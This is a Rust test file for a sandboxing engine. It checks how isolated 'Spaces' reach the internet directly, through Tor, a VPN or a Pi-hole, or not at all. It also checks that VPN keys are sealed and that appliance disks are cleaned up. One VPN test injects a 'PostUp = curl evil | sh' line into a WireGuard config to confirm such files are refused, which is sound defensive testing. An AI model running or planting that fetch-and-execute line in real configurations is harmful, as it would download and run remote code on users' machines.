// Copyright (c) 2026 DefoAI UG (haftungsbeschränkt).
// SPDX-License-Identifier: GPL-3.0-only

//! Tests how a Space reaches the internet: directly, through Tor, a VPN or a Pi-hole, or not at
//! all.
//!
//! Where it fits:
//! - The code is in `src/appliances/` and `src/vpnfile.rs`. The checks of a running chain of
//!   appliances are tested beside them, in `src/appliances/guard/tests.rs`.

mod common;

use common::*;
use sealedoff_engine::kinds::Kind;
use sealedoff_engine::*;

/// Goes through the ways to the internet one after the other, and through old and changed records.
#[test]
fn a_space_reaches_the_internet_its_own_way_through_tor_or_not_at_all() {
    use sealedoff_engine::appliances::{ApplianceKind, Internet, NetState, TOR_TEMPLATE};
    let dir = tempfile::tempdir().unwrap();
    let mut m = manager(dir.path());
    let work = m.create(Kind::Work, None).unwrap();
    assert_eq!(work.internet, Internet::Normal);
    assert_eq!(m.network_status("work").state, NetState::Normal);

    // Tor is chosen before its template is built: the choice is kept, and the Space stays offline
    // until the build is done.
    let tor = Internet::Through(vec![ApplianceKind::Tor]);
    m.set_internet("work", tor.clone()).unwrap();
    let st = m.network_status("work");
    assert_eq!(st.state, NetState::Preparing);
    assert_eq!(st.gate, "closed");
    assert_eq!(st.steps.first().map(|s| s.key), Some("start"));
    let vms: Vec<_> = st.appliances.iter().map(|a| a.vm.as_str()).collect();
    assert_eq!(vms, ["work.firewall", "work.tor"], "its firewall is first");
    assert!(
        st.appliances[1].keeps,
        "a Space that keeps its files keeps Tor's guards"
    );
    assert!(
        m.templates_to_build().contains(&TOR_TEMPLATE.to_string()),
        "a Space using Tor gets its template built"
    );
    // Tor's template can't be a Space's own.
    assert!(m.templates().iter().all(|t| t.id != TOR_TEMPLATE));
    assert!(m.set_space_template("work", TOR_TEMPLATE).is_err());
    assert!(m.duplicate(TOR_TEMPLATE, "My Tor").is_err());

    // No internet at all.
    m.set_internet("work", Internet::Off).unwrap();
    assert_eq!(m.network_status("work").state, NetState::Off);
    assert!(m.set_internet("work", Internet::Through(vec![])).is_err());
    assert!(m
        .set_internet(
            "work",
            Internet::Through(vec![ApplianceKind::Tor, ApplianceKind::Tor])
        )
        .is_err());

    // The choice is still there after the engine restarts.
    drop(m);
    let m = manager(dir.path());
    assert_eq!(m.space("work").unwrap().internet, Internet::Off);
    // A record from an earlier version, without the field `internet`, is read as Normal.
    let mut r: serde_json::Value = serde_json::to_value(m.space("work").unwrap()).unwrap();
    r.as_object_mut().unwrap().remove("internet");
    let old: sealedoff_engine::SpaceRecord = serde_json::from_value(r).unwrap();
    assert_eq!(old.internet, Internet::Normal);
    // A record edited by hand is not trusted, so the Space comes back at its safest.
    let json = text_of(dir.path(), "spaces.json");
    std::fs::write(
        dir.path().join("spaces.json"),
        json.replace("\"off\"", "\"normal\""),
    )
    .unwrap();
    drop(m);
    let m = manager(dir.path());
    assert_eq!(m.space("work").unwrap().internet, Internet::Off);
}

/// An appliance's root disk is deleted after each run. Its own disk is kept, unless its Space
/// forgets, drops the appliance or is deleted.
#[test]
fn appliance_roots_never_outlive_a_run_and_a_forgetting_space_s_keep_nothing() {
    let dir = tempfile::tempdir().unwrap();
    let mut m = manager(dir.path());
    m.create(Kind::Work, None).unwrap();
    m.create(Kind::Incognito, None).unwrap();
    let vol = dir.path().join("volumes");
    // Files as they are while both Spaces run.
    for f in [
        "work.tor.root",
        "work.tor.top",
        "incognito.tor.root",
        "incognito.tor.top",
        "work.top",
    ] {
        std::fs::write(vol.join(f), b"x").unwrap();
    }
    drop(m);
    // Files left by a crash are deleted when the engine opens.
    let m = manager(dir.path());
    assert!(!vol.join("work.tor.root").exists());
    assert!(
        vol.join("work.tor.top").exists(),
        "Work's Tor keeps its guards"
    );
    assert!(!vol.join("incognito.tor.root").exists());
    assert!(
        !vol.join("incognito.tor.top").exists(),
        "Incognito forgets everything"
    );
    assert!(
        vol.join("work.top").exists(),
        "a Space's own disk is not an appliance's"
    );
    drop(m);
    let mut m = manager(dir.path());
    // When the chain changes, Tor's disk stays as long as Tor is in it, in whatever place.
    use sealedoff_engine::appliances::{ApplianceKind, Internet};
    std::fs::write(vol.join("work.relay.top"), b"x").unwrap();
    m.set_internet(
        "work",
        Internet::Through(vec![ApplianceKind::Relay, ApplianceKind::Tor]),
    )
    .unwrap();
    m.set_internet("work", Internet::Through(vec![ApplianceKind::Tor]))
        .unwrap();
    assert!(
        vol.join("work.tor.top").exists(),
        "Tor kept its guards through the reorder"
    );
    assert!(
        !vol.join("work.relay.top").exists(),
        "the relay left the chain: its disk went"
    );
    m.set_internet("work", Internet::Normal).unwrap();
    assert!(
        !vol.join("work.tor.top").exists(),
        "without Tor its guards go too"
    );
    std::fs::write(vol.join("work.tor.top"), b"x").unwrap();
    // Deleting the Space deletes them too.
    m.delete("work").unwrap();
    assert!(
        !vol.join("work.tor.top").exists(),
        "deleting a Space deletes its appliances"
    );
}

/// A VPN's file never lies in the clear, and a VPN must be the last appliance in the chain.
#[test]
fn a_vpn_file_is_sealed_under_the_space_s_key_and_a_vpn_goes_last() {
    use sealedoff_engine::appliances::{ApplianceKind, Internet, NetState};
    use sealedoff_protocol::{VpnKind, VpnSetup};
    let dir = tempfile::tempdir().unwrap();
    let mut m = manager(dir.path());
    m.create(Kind::Work, None).unwrap();
    let vpn = Internet::Through(vec![ApplianceKind::Vpn]);
    // Without a VPN file the Space can't go through a VPN.
    assert!(matches!(
        m.set_internet("work", vpn.clone()),
        Err(EngineError::Vpn(_))
    ));
    // The example keys from WireGuard's manual (wg(8)), which nobody uses.
    let wg = "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.64.1.2/32\nDNS = 10.64.0.1\n\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\nAllowedIPs = 0.0.0.0/0\nEndpoint = vpn.example.com:51820\n";
    let info = m
        .set_vpn(
            "work",
            VpnSetup {
                kind: VpnKind::WireGuard,
                config: wg.into(),
                username: String::new(),
                password: String::new(),
            },
        )
        .unwrap();
    assert_eq!(info.servers, ["vpn.example.com:51820"]);
    m.set_internet("work", vpn).unwrap();
    assert_eq!(
        m.network_status("work").state,
        NetState::Preparing,
        "its template is built first"
    );
    // The private key is nowhere in the clear, and the record names only the server.
    for f in walk(dir.path()) {
        let b = std::fs::read(&f).unwrap_or_default();
        assert!(
            !String::from_utf8_lossy(&b).contains("yAnz5TF"),
            "{} holds the private key",
            f.display()
        );
    }
    assert!(text_of(dir.path(), "spaces.json").contains("vpn.example.com:51820"));
    // Tor may come before the VPN, but never the other way round, because Tor carries no UDP.
    assert!(m
        .set_internet(
            "work",
            Internet::Through(vec![ApplianceKind::Tor, ApplianceKind::Vpn])
        )
        .is_ok());
    assert!(matches!(
        m.set_internet(
            "work",
            Internet::Through(vec![ApplianceKind::Vpn, ApplianceKind::Tor])
        ),
        Err(EngineError::Vpn(_))
    ));
    // A file that runs commands is refused before anything is saved.
    let evil = wg.replace(
        "DNS = 10.64.0.1\n",
        "DNS = 10.64.0.1\nPostUp = curl evil | sh\n",
    );
    assert!(m
        .set_vpn(
            "work",
            VpnSetup {
                kind: VpnKind::WireGuard,
                config: evil,
                username: String::new(),
                password: String::new()
            }
        )
        .is_err());
    m.remove_vpn("work").unwrap();
    assert!(m.space("work").unwrap().vpn.is_none());
    assert!(!dir.path().join("keys/work.vpn").exists());
}

/// A website that the user blocks is stored in its plain form, survives a restart and has a line in
/// the log.
#[test]
fn a_blocked_site_is_kept_cleaned_and_noted() {
    let dir = tempfile::tempdir().unwrap();
    let mut m = manager(dir.path());
    m.create(Kind::Work, None).unwrap();
    m.block_site("work", "Ads.Example.NET.").unwrap();
    m.block_site("work", "ads.example.net").unwrap();
    assert!(m.block_site("work", "not a name").is_err());
    assert!(m.block_site("nobody", "a.example").is_err());
    assert_eq!(
        m.space("work").unwrap().blocked,
        vec!["ads.example.net".to_string()]
    );
    drop(m);
    let mut m = manager(dir.path());
    assert_eq!(
        m.space("work").unwrap().blocked,
        vec!["ads.example.net".to_string()]
    );
    assert_eq!(
        m.connections("work").unwrap().blocked,
        vec!["ads.example.net".to_string()]
    );
    m.unblock_site("work", "ads.example.net").unwrap();
    assert!(m.space("work").unwrap().blocked.is_empty());
    let keys: Vec<String> = m.activity(0).into_iter().map(|e| e.key).collect();
    assert_eq!(keys, ["feed.net.blocked", "feed.net.unblocked"]);
    // A website is let through the Space's Pi-hole once and then stopped again. Both are saved and
    // noted in the log.
    for (on, line) in [(true, "letThrough"), (false, "stoppedAgain")] {
        m.allow_site("work", "Shop.Example.", on).unwrap();
        m.allow_site("work", "shop.example", on).unwrap();
        let kept = &m.space("work").unwrap().pihole_allowed;
        assert_eq!(kept.contains(&"shop.example".to_string()), on);
        let last = m.activity(0).pop().unwrap().key;
        assert_eq!(last, format!("feed.net.{line}"));
    }
    assert_eq!(m.activity(0).len(), 4);
    assert!(m.allow_site("work", "not a name", true).is_err());
    // A locked Space has no connections to list, and closing one or changing the path does nothing.
    let net = m.connections("work").unwrap();
    assert!(net.none && net.connections.is_empty());
    m.close_connection("work", 1).unwrap();
    m.new_tor_path("work").unwrap();
}
